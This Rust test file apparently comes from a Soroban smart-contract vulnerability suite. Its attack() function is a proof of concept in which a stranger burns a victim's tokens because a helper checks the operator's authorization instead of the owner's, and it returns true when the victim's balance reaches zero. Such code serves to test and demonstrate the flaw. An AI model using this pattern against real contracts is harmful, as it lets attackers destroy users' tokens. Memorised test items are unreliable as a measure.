// A helper authorizes the operator instead of the owner, so anyone burns a victim's tokens.

use super::*;
use crate::support::*;
use soroban_sdk::testutils::Address as _;

pub fn attack() -> bool {
    let env = Env::default();
    let (victim, stranger) = (Address::generate(&env), Address::generate(&env));
    let id = env.register(Token, (victim.clone(), 100i128));
    let client = TokenClient::new(&env, &id);
    env.mock_all_auths();
    client.burn(&victim, &victim, &10);

    only_signer(
        &env,
        &stranger,
        &id,
        "burn",
        (stranger.clone(), victim.clone(), 90i128),
    );
    let _ = client.try_burn(&stranger, &victim, &90);
    client.balance(&victim) == 0
}
